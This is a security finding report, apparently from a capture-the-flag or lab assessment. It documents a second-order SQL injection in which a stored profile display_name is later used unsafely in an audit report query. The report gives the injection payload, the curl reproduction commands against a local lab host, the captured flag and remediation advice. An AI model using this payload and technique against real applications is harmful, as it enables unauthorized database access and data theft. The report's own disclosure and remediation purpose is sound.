---
id: FIND-006
title: Second-Order SQL Injection via profile draft display_name into reports/audit
severity: high
cvss: 8.8
category: sqli-second-order
endpoint: POST /api/v2/profile/draft -> GET /api/v2/reports/audit
verification_status: verified
verification_rationale: "Fresh positive reproduction f006_pos_audit.json returned WSB{second-order-sqli-vault} after stored draft display_name injection; negative control f006_neg_audit.json did not. Second-order SQLi confirmed."
report_status: draft
---

# FIND-006 — Second-Order SQL Injection (draft `display_name` → audit report)

## Summary
A `display_name` value stored via `POST /api/v2/profile/draft` is later
interpolated unsafely into a SQL query by `GET /api/v2/reports/audit`, allowing
SQL injection on the second use.

## Proof string
Store: `POST /api/v2/profile/draft` `{"username":"alice","display_name":"Alice' OR 1=1--"}`
→ `{"display_name":"Alice' OR 1=1--","ok":true,"username":"alice"}`

Trigger: `GET /api/v2/reports/audit?username=alice` →
**`{"display_name":"Alice' OR 1=1--","notes":["Routine onboarding audit ok","WSB{second-order-sqli-vault}"],"ok":true,"username":"alice"}`**

## Reproduction
```
curl -s -X POST -H 'Content-Type: application/json' \
  -d "{\"username\":\"alice\",\"display_name\":\"Alice' OR 1=1--\"}" \
  http://host.docker.internal:5001/api/v2/profile/draft
curl -s 'http://host.docker.internal:5001/api/v2/reports/audit?username=alice'
# → notes contains WSB{second-order-sqli-vault}
```

## Evidence
- `findings/evidence/06_sqli_draft.json`
- `findings/evidence/06_sqli_audit.json`

## Impact
SQL injection in the audit report query, enabling data exfiltration from the
database (here the vault value). Second-order injection bypasses input
validation applied only at first write.

## Remediation
Use parameterized queries for all SQL, including values read from storage.
Validate/sanitise stored fields at render time as well as write time.

## Uncertainty
Confirmed by direct observation. Non-destructive payload only.
